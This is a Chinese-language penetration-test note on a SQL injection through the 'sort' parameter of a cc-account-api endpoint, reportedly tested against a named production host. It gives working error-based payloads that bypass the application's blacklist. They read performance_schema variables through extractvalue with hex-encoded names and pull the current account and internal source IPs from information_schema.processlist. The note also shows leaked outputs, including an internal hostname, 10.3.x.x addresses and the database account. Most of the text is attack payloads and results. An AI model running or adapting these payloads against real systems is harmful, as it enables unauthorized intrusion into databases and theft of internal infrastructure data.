# cc-account-api sort 注入的系统变量读取绕过（Y1 生产实测）

## 背景
同族 cc-account-api（/api/agent/teamDetailDay，sort 拼进 ORDER BY）的应用层黑名单会静默吞掉：
- `user()` → 200/53B 空 list
- `session_user()` → 200/53B
- `@@hostname`、`@@datadir` 等一切 `@@` → 200/53B
- `load_file(...)` → 200/53B

判读纪律：200 空 list ≠ 无注入，是被黑名单回落。

## 可用替代通道（2026-11-06 acc.y1online.net 实测）
`performance_schema.global_variables` 未被黑名单覆盖，且 cc_backend 账号有读权限：

```
sort=desc,extractvalue(1,concat(0x7e,(select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65 limit 1)))
→ 500 XPATH syntax error: '~ip-172-30-0-123'
```

hex 对照：
| 变量 | variable_name hex |
|---|---|
| hostname | 0x686f73746e616d65 |
| port | 0x706f7274 |
| version_compile_os | 0x76657273696f6e5f636f6d70696c655f6f73 |
| datadir | 0x64617461646972 |

## 当前身份与拓扑
- 当前账号（processlist 通道，绕开 user() 黑名单）：
  `(select user from information_schema.processlist where id=connection_id())` → `cc_backend`
- 连接来源 IP 聚合：
  `(select group_concat(distinct concat(user,0x40,substring_index(host,0x3a,1)) separator 0x3b) from information_schema.processlist)`
  → `cc_backend@10.3.135.222;cc_backend@10.3.152.252;...`（Y1 生产 app 在 10.3.0.0/16）
- `mysql.user` 读不了：`1142 SELECT command denied to user 'cc_backend'@'10.3.135.222' for table 'user'`（报错本身给出完整账号@来源 IP）

## 判据/证伪
- 成立：version() 回 '~8.0.42' 且 performance_schema 查询回 '~<非空>'。
- 不成立：performance_schema 查询回 200/53B（同样被黑名单）或 1142 权限拒绝。